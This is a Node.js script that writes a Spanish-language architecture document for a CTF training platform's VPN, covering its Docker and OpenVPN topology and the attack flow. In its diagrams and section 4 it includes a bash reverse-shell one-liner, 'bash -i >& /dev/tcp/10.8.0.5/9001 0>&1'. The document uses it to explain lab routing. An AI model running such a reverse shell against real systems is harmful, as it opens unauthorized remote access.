const fs = require('fs');

const diagram1 = `graph TD
    subgraph EXTERNAL["Estudiante"]
        PC["Laptop del Hacker\\nIP: 10.8.0.5"]
    end
    INTERNET((Internet))
    subgraph DOCKER["Docker Engine"]
        OVPN["ctf-openvpn\\nIP: 10.8.0.1"]
        subgraph NET_APP["app_network"]
            NEST["Backend NestJS"]
        end
        subgraph NET_VPN["vpn_network"]
            V1["Victima 1\\nIP: 10.8.0.10"]
        end
    end
    PC -->|"UDP 1194"| INTERNET
    INTERNET --> OVPN
    NEST -.->|"docker API"| V1
    NEST -.->|"OVPN certs"| OVPN
    OVPN -->|"Ruta Iptables"| NET_VPN
    style PC fill:#e8f4fd,stroke:#2196F3
    style OVPN fill:#fef3c7,stroke:#F59E0B
    style NEST fill:#f0fdf4,stroke:#16A34A
    style V1 fill:#fce7f3,stroke:#DB2777`;

const diagram2 = `sequenceDiagram
    actor E as Laptop
    participant N as API Backend
    participant O as Contenedor VPN
    participant V as Victima Docker

    E->>N: Click Iniciar Lab
    N-->>V: Crea contenedor 10.8.0.10
    N-->>E: Descarga credenciales
    
    E->>O: openvpn conectar
    O-->>E: VPN conectada (IP 10.8.0.5)
    
    E->>O: Ataca a 10.8.0.10
    O->>V: Enruta trafico
    V-->>O: Respuesta
    O-->>E: Recibe resultados`;

const diagram3 = `sequenceDiagram
    actor H as Hacker En Casa
    participant V as Victima En Cloud
    
    H->>H: Escucha puerto 9001
    H->>V: Inyecta Payload HTTP Reverse Shell
    Note right of V: bash -i >& /dev/tcp/10.8.0.5/9001 0>&1
    
    V->>H: (TCP SYN) Hacia 10.8.0.5:9001
    Note left of H: La VPN rutea de vuelta
    H-->>V: TCP Aceptado
    V->>H: Shell Activa`;

const url1 = "https://quickchart.io/mermaid?bkg=white&text=" + encodeURIComponent(diagram1);
const url2 = "https://quickchart.io/mermaid?bkg=white&text=" + encodeURIComponent(diagram2);
const url3 = "https://quickchart.io/mermaid?bkg=white&text=" + encodeURIComponent(diagram3);

const content = `# 📡 Arquitectura Profunda de la VPN

Este documento explica de forma extremadamente detallada el porqué y el cómo de la implementación VPN en nuestra plataforma CTF.

> **¡Hey!** Como tu lector de Markdown aparentemente **no soporta Mermaid de forma nativa**, he reescrito el documento para extraer los diagramas como **imágenes incrustadas estáticas** desde \`quickchart.io\`. Ahora deberías poder visualizar todo perfectamente sin importar en qué programa o framework estés abriendo el .md.

---

## 1. Historia y Origen: ¿Por qué usamos una VPN?

En los inicios, los laboratorios requerían MVs pesadas para el atacante o exponían los servidores. Hoy, el modelo **Host-to-Site** es el predilecto: sólo alojamos la máquina vulnerable en la nube, y el atacante usa su propio sistema. 

**En nuestra arquitectura NO hay una "máquina atacante" dockerizada.** Tu laptop hace todo el trabajo.

---

## 2. Topología de Red

El contenedor \`ctf-openvpn\` actúa de puente entre la red \`app_network\` y la \`vpn_network\`.

![Topologia de Red](${url1})

---

## 3. Flujo de Ataque

El atacante despliega la máquina desde NestJS, se conecta a la VPN, y todo su escaneo Nmap (TCP/UDP) se redirige fluidamente por Iptables hacia la víctima:

![Flujo Conexión](${url2})

---

## 4. El Flujo Bidireccional Crítico (Reverse Shell)

Si inyectamos una shell mediante \`bash -i >& /dev/tcp/10.8.0.5/9001 0>&1\`, la red rutea correctamente hacia atrás debido a que la VPN mantiene la conexión Viva.

![Reverse Shell](${url3})

### Resumen Técnico

- **Cero máquinas atacantes virtuales:** Ahorramos recursos computacionales.
- **UDP Libre de TCP Meltdown:** Operar bajo UDP 1194 significa que los exploits TCP internos no sufrirán latencias severas ni caídas en cascada.
- **Routing Elegante:** El uso estricto de Iptables/NAT dentro del contenedor \`ctf-openvpn\` reemplaza la necesidad de redes complejas. Todo viaja natural.
`;

fs.writeFileSync('d:\\cibersistema\\VPN_ARQUITECTURA.md', content);
console.log('Document updated via quickchart.io HTTP images.');
